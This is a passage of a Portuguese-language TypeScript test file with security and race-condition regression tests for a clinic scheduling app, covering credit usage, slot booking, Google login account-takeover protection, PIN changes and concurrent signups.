  assert.deepEqual({ ...n }, { termo_aceito: 1, termo_origem: "agenda_publica" });
});

test("rodada 3, corridas: dois cliques em usar crédito gastam 1; dois cancelamentos devolvem 1; a última vaga não sai duas vezes", async () => {
  const { req, sqlite } = setup();
  const loja = await criarConsultorio(req, "Consultório Corrida");
  const { sessao, psicologo } = await primeiros(req, loja.tenant);
  const telefone = "81943434343";
  const agendar = (hora: string, tel = telefone, nome = "Paciente Corrida") => req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
    nome, telefone: tel, sessao_id: sessao, psicologo_id: psicologo, data: proximoDiaUtil(3), hora, termo_aceito: true,
  });
  const primeira = await agendar("08:00");
  const paciente = sqlite.prepare("SELECT id FROM pacientes WHERE tenant_id = ? AND phone = ?").get(loja.tenant, telefone) as { id: number };
  const pacoteId = (sqlite.prepare("SELECT id FROM pacotes WHERE tenant_id = ? LIMIT 1").get(loja.tenant) as { id: number }).id;
  assert.equal((await req("POST", `/api/owner/pacientes/${paciente.id}/pacote`, { pacote_id: pacoteId, forma_pagamento: "pix" }, loja.auth)).status, 201);
  const creditos = () => (sqlite.prepare("SELECT creditos_restantes FROM pacotes_pacientes WHERE tenant_id = ? AND paciente_id = ?").get(loja.tenant, paciente.id) as { creditos_restantes: number }).creditos_restantes;
  const inicial = creditos();
  const id = (sqlite.prepare("SELECT id FROM agendamentos WHERE identifier = ?").get(primeira.body.identifier) as { id: number }).id;

  const usos = await Promise.all(Array.from({ length: 8 }, () => req("POST", `/api/owner/agendamentos/${id}/usar-credito`, {}, loja.auth)));
  assert.equal(usos.filter((r) => r.status === 200).length, 1, JSON.stringify(usos.map((r) => r.status)));
  assert.equal(creditos(), inicial - 1, "dois cliques gastaram mais de um crédito");

  const cancelamentos = await Promise.all(Array.from({ length: 6 }, () => req("PATCH", `/api/owner/agendamentos/${id}/status`, { status: "cancelado" }, loja.auth)));
  assert.ok(cancelamentos.some((r) => r.status === 200));
  assert.equal(creditos(), inicial, "cancelamentos simultâneos devolveram mais de um crédito");

  // Sessão individual (capacidade 1): cinco pedidos ao mesmo tempo, uma vaga.
  const juntos = await Promise.all(Array.from({ length: 5 }, (_, i) => agendar("14:00", `8194000000${i}`, `Paciente ${i}`)));
  assert.ok(juntos.every((r) => r.status === 201), JSON.stringify(juntos.map((r) => r.body)));
  const ativos = (sqlite.prepare(
    "SELECT COUNT(*) as n FROM agendamentos WHERE tenant_id = ? AND scheduled_date = ? AND start_time = '14:00' AND status IN ('agendado','confirmado')",
  ).get(loja.tenant, proximoDiaUtil(3)) as { n: number }).n;
  assert.equal(ativos, 1, "a mesma vaga saiu para mais de um paciente");
  assert.equal(juntos.filter((r) => r.body.lista_espera === false).length, 1);
});

test("rodada 3, google: id do Google plantado na conta da vítima não entra com o token verdadeiro do atacante (409)", async (t) => {
  const original = globalThis.fetch;
  const clientId = "cliente.apps.googleusercontent.com";
  // O Google confirma o token do atacante: o e-mail é o dele, não o da vítima.
  globalThis.fetch = (async () => new Response(JSON.stringify({
    aud: clientId, iss: "accounts.google.com", email_verified: "true",
    exp: String(Math.floor(Date.now() / 1000) + 600), email: "atacante@gmail.com", sub: "google-do-atacante", name: "Atacante",
  }), { status: 200 })) as typeof fetch;
  t.after(() => { globalThis.fetch = original; });
  const { req, sqlite } = setup({ GOOGLE_CLIENT_ID: clientId });
  const vitima = await criarConsultorio(req, "Consultório Plantado");
  // O código antigo gravou o google_sub do atacante na conta da vítima.
  sqlite.prepare("UPDATE tenant_contas SET google_sub = 'google-do-atacante' WHERE email = ?").run(vitima.email);
  const r = await req("POST", "/api/auth/google", { id_token: "token-verdadeiro-do-atacante" });
  assert.equal(r.status, 409, JSON.stringify(r.body));
  assert.equal(r.body.token, undefined);
  assert.equal(r.body.tenant, undefined);
  // O dono de verdade (e-mail igual, maiúsculas à parte) entra.
  sqlite.prepare("UPDATE tenant_contas SET email = ? WHERE tenant_id = ?").run("ATACANTE@gmail.com", vitima.tenant);
  const dono = await req("POST", "/api/auth/google", { id_token: "token-do-dono" });
  assert.equal(dono.status, 200, JSON.stringify(dono.body));
  assert.equal(dono.body.tenant, vitima.tenant);
});

test("rodada 3, PIN: trocar pede o PIN atual ou a senha, exige 6 a 8 dígitos, derruba os tokens antigos; o PIN antigo de 4 ainda entra", async () => {
  const { req, sqlite } = setup();
  const loja = await criarConsultorio(req, "Consultório PIN");
  // Sem PIN ainda: o dono logado cria (6 a 8 dígitos).
  assert.equal((await req("POST", "/api/owner/pin", { pin_novo: "1234" }, loja.auth)).status, 400);
  const criado = await req("POST", "/api/owner/pin", { pin_novo: "135790" }, loja.auth);
  assert.equal(criado.status, 200, JSON.stringify(criado.body));
  const auth = { authorization: `Bearer ${criado.body.token}`, "x-facin-tenant": loja.tenant };
  assert.equal((await req("GET", "/api/owner/me", undefined, loja.auth)).status, 401, "o token de antes da troca ainda vale");
  // Token roubado sozinho não troca o PIN existente.
  for (const prova of [{}, { pin_atual: "000000" }, { senha: "senha-errada" }]) {
    const r = await req("POST", "/api/owner/pin", { pin_novo: "999999", ...prova }, { ...auth, "cf-connecting-ip": "203.0.113.50" });
    assert.equal(r.status, 401, JSON.stringify(prova));
  }
  // Nem pelo setup.
  assert.equal((await req("POST", "/api/owner/setup", { pin: "999999" }, auth)).status, 409);
  assert.equal((await req("POST", "/api/owner/login", { pin: "999999" }, { "x-facin-tenant": loja.tenant })).status, 401);
  // Com o PIN atual troca; com a senha da conta também.
  const comPin = await req("POST", "/api/owner/pin", { pin_novo: "24681357", pin_atual: "135790" }, auth);
  assert.equal(comPin.status, 200, JSON.stringify(comPin.body));
  const auth2 = { authorization: `Bearer ${comPin.body.token}`, "x-facin-tenant": loja.tenant };
  const comSenha = await req("POST", "/api/owner/pin", { pin_novo: "86420864", senha: "senha123" }, auth2);
  assert.equal(comSenha.status, 200, JSON.stringify(comSenha.body));
  assert.equal((await req("POST", "/api/owner/login", { pin: "86420864" }, { "x-facin-tenant": loja.tenant })).status, 200);
  // PIN antigo de 4 dígitos (de antes da regra) ainda entra no login.
  const { hashPin } = await import("./core/cripto.ts");
  sqlite.prepare("UPDATE owner_auth SET pin_hash = ? WHERE tenant_id = ?").run(await hashPin("4321"), loja.tenant);
  assert.equal((await req("POST", "/api/owner/login", { pin: "4321" }, { "x-facin-tenant": loja.tenant, "cf-connecting-ip": "203.0.113.51" })).status, 200);
});

test("rodada 3, piloto: o primeiro PIN do default só sai com o segredo do suporte; sem o segredo no Worker, 404", async () => {
  // Banco novo, nenhuma linha em owner_auth: antes, o primeiro anônimo criava o PIN.
  const semSegredo = setup({ FACIN_SUPORTE_TOKEN: "" });
  assert.equal((await semSegredo.req("POST", "/api/owner/setup", { pin: "123456" })).status, 404);
  assert.equal((await semSegredo.req("POST", "/api/owner/setup", { pin: "123456" }, PELO_SUPORTE)).status, 404);
  assert.equal((await semSegredo.req("PUT", "/api/suporte/acesso/default", { pin: "123456" }, PELO_SUPORTE)).status, 404);
  assert.equal((semSegredo.sqlite.prepare("SELECT COUNT(*) as n FROM owner_auth").get() as { n: number }).n, 0);

  const { req, sqlite } = setup();
  assert.equal((await req("POST", "/api/owner/setup", { pin: "123456" })).status, 404);
  assert.equal((await req("POST", "/api/owner/setup", { pin: "123456" }, { "x-facin-suporte": "chute" })).status, 404);
  assert.equal((sqlite.prepare("SELECT COUNT(*) as n FROM owner_auth").get() as { n: number }).n, 0);
  assert.equal((await req("POST", "/api/owner/setup", { pin: "123456" }, PELO_SUPORTE)).status, 200);
  assert.equal((await req("POST", "/api/owner/login", { pin: "123456" })).status, 200);

  // Pelo suporte, o acesso de um consultório sem entrada (modo aberto antigo).
  const loja = await criarConsultorio(req, "Consultório Sem Entrada");
  assert.equal((await req("PUT", `/api/suporte/acesso/${loja.tenant}`, { pin: "112233" })).status, 401);
  assert.equal((await req("PUT", `/api/suporte/acesso/${loja.tenant}`, { pin: "1122" }, PELO_SUPORTE)).status, 400);
  assert.equal((await req("PUT", "/api/suporte/acesso/nao-existe", { pin: "112233" }, PELO_SUPORTE)).status, 404);
  assert.equal((await req("PUT", `/api/suporte/acesso/${loja.tenant}`, { pin: "112233" }, PELO_SUPORTE)).status, 200);
  assert.equal((await req("GET", "/api/owner/me", undefined, loja.auth)).status, 401, "o token de antes do suporte ainda vale");
  assert.equal((await req("POST", "/api/owner/login", { pin: "112233" }, { "x-facin-tenant": loja.tenant })).status, 200);
});

test("rodada 3: cancelar devolve o crédito ao pacote de onde ele saiu; dois cadastros simultâneos do mesmo e-mail não trocam a senha um do outro", async () => {
  const { req, sqlite } = setup();
  const loja = await criarConsultorio(req, "Consultório Devolução");
  const { sessao, psicologo } = await primeiros(req, loja.tenant);
  const telefone = "81954545454";
  const primeira = await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
    nome: "Paciente Dois Pacotes", telefone, sessao_id: sessao, psicologo_id: psicologo, data: proximoDiaUtil(2), hora: "08:00", termo_aceito: true,
  });
  const paciente = sqlite.prepare("SELECT id FROM pacientes WHERE tenant_id = ? AND phone = ?").get(loja.tenant, telefone) as { id: number };
  const pacoteId = (sqlite.prepare("SELECT id FROM pacotes WHERE tenant_id = ? LIMIT 1").get(loja.tenant) as { id: number }).id;
  for (let i = 0; i < 2; i++) {
    assert.equal((await req("POST", `/api/owner/pacientes/${paciente.id}/pacote`, { pacote_id: pacoteId, forma_pagamento: "pix" }, loja.auth)).status, 201);
  }
  const [antigo, novo] = sqlite.prepare("SELECT id FROM pacotes_pacientes WHERE tenant_id = ? AND paciente_id = ? ORDER BY id").all(loja.tenant, paciente.id) as Array<{ id: number }>;
  sqlite.prepare("UPDATE pacotes_pacientes SET comprado_em = '2020-01-01' WHERE id = ?").run(antigo.id);
  const saldo = (id: number) => (sqlite.prepare("SELECT creditos_restantes FROM pacotes_pacientes WHERE id = ?").get(id) as { creditos_restantes: number }).creditos_restantes;
  const [a0, n0] = [saldo(antigo.id), saldo(novo.id)];
  const id = (sqlite.prepare("SELECT id FROM agendamentos WHERE identifier = ?").get(primeira.body.identifier) as { id: number }).id;
  assert.equal((await req("POST", `/api/owner/agendamentos/${id}/usar-credito`, {}, loja.auth)).status, 200);
  assert.deepEqual([saldo(antigo.id), saldo(novo.id)], [a0 - 1, n0], "o crédito não saiu do pacote mais antigo");
  assert.equal((await req("PATCH", `/api/owner/agendamentos/${id}/status`, { status: "cancelado" }, loja.auth)).status, 200);
  assert.deepEqual([saldo(antigo.id), saldo(novo.id)], [a0, n0], "o crédito voltou para outro pacote");

  const cadastros = await Promise.all(["senha-da-pessoa-a", "senha-da-pessoa-b"].map((senha, i) => req("POST", "/api/auth/cadastro", {
    email: "disputa@consultorio.com", senha, nome_psicologos: `Disputa ${i}`,
  }, { "cf-connecting-ip": `198.51.100.${200 + i}` })));
  const criados = cadastros.filter((r) => r.status === 201);
  assert.equal(criados.length, 1, JSON.stringify(cadastros.map((r) => r.status)));
  const vencedor = ["senha-da-pessoa-a", "senha-da-pessoa-b"][cadastros.indexOf(criados[0])];
  const login = await req("POST", "/api/auth/login", { email: "disputa@consultorio.com", senha: vencedor }, { "cf-connecting-ip": "198.51.100.210" });
  assert.equal(login.status, 200, "a senha de quem criou a conta foi trocada pelo outro cadastro");
});
